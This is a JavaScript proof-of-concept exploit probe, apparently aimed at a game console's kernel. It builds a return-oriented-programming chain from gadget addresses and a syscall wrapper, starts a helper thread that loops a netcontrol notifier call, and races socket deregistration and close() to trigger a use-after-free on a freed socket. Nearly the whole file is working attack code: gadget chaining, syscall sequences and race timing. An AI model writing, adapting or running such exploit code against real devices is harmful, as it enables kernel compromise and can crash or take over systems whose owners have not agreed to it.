// probe95 — netcontrol cmd 3/7 + notifier race (UAF attempt).
//
// 14.00 notifier (cmd 0x20000010 -> 0x80cf3a70) copies the registered socket
// pointer under the table locks, releases them, then writes/locks/reads the
// socket with no reference. cmd 7 drops the registration's fget reference and
// close(fd) drops the caller's; if both land inside that unlocked window, the
// socket is freed and the notifier touches freed memory.
//
// Design: one AF_INET socket (fd 5 in this harness), register it, start a
// helper thread that loops the notifier with ifindex 1, then in the main chain
// sleep 1 ms, cmd 7, close(5), recreate and repeat. Five attempts.
//
// WARNING: this is the UAF experiment. It can panic/reboot the console. The
// helper thread runs an infinite notifier loop and is never reaped.
const P95_IFINDEX = 1;
const P95_FD = 5;
const P95_ATTEMPTS = 5;

function poc_run() {
  const b = Number(native_context.targets.errno_fn) - OFFSETS.lk_errno;
  const t = native_context.targets;
  const w = (a, v) => write64(a, v);
  const m = (n) => {
    const p = malloc(n);
    for (let i = 0; i < n; i++) write8(p + i, 0);
    return p;
  };

  const data = m(8);
  const dummy = m(4);
  const ts = m(0x10);
  w(ts, 0);
  w(ts + 8, 1000000); // 1 ms

  // Helper thread: infinite notifier loop.
  const st = m(0x800);
  const tl = m(0x40);
  const ct = m(8);
  const pt = m(8);
  const H = st + 0x400;
  let ci = 0;
  const e = (x) => {
    w(H + ci * 8, x);
    ci++;
  };
  const pr = (g, x) => {
    e(g);
    e(x);
  };
  pr(t.pop_rax, 99);
  pr(t.pop_rdi, P95_IFINDEX);
  pr(t.pop_rsi, 0x20000010);
  pr(t.pop_rdx, dummy);
  pr(t.pop_rcx, 4);
  pr(t.pop_r8, 0);
  pr(t.pop_r9, 0);
  e(t.syscall_wrapper);
  e(t.pop_rsp);
  e(H); // loop forever

  const param = m(0x68);
  w(param, t.pop_rax);
  w(param + 0x10, st);
  w(param + 0x18, 0x400);
  w(param + 0x20, tl);
  w(param + 0x30, ct);
  w(param + 0x38, pt);

  const calls = [];
  const sock = () => calls.push({ rax: 97, address: t.syscall_wrapper, args: [2, 1, 0, 0, 0, 0], tag: 'sock' });
  const reg = () => {
    w(data, P95_FD);
    calls.push({ rax: 99, address: t.syscall_wrapper, args: [P95_IFINDEX, 0x20000003, data, 8, 0, 0], tag: 'reg' });
  };
  const rel = () => {
    w(data, P95_FD);
    calls.push({ rax: 99, address: t.syscall_wrapper, args: [P95_IFINDEX, 0x20000007, data, 8, 0, 0], tag: 'rel' });
  };
  const close5 = () => calls.push({ rax: 6, address: t.syscall_wrapper, args: [P95_FD, 0, 0, 0, 0, 0], tag: 'close' });
  const sleep = () => calls.push({ rax: 240, address: t.syscall_wrapper, args: [ts, 0, 0, 0, 0, 0], tag: 'sleep' });

  sock();
  reg();
  calls.push({ address: b + 0x1d470, args: [param, 0x68], tag: 'thr' });
  for (let k = 0; k < P95_ATTEMPTS; k++) {
    sleep();
    rel();
    close5();
    if (k + 1 < P95_ATTEMPTS) {
      sock();
      reg();
    }
  }
  sleep();
  calls.push({ address: t.errno_fn, args: [], tag: 'errno' });

  globalThis.PROBE_OUTPUTS = [];
  return calls;
}
